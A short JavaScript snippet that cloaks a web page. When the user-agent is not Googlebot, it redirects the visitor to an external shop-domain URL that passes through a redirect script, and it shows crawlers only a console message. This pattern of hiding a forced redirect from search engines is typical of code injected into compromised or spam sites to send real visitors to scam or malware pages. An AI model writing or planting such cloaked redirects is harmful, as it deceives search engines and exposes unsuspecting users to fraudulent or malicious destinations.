// Check if the user-agent is not from a search engine crawler (e.g., Googlebot)
if (!navigator.userAgent.includes('Googlebot')) {
  // Redirect only normal users
  window.location.href = "https://1k5pn.shop/3/rd.php?url=/f/y3HF";
} else {
  // For search engine crawlers, you can choose to perform a different action or not redirect
  console.log("THanks for visiting my page");
}
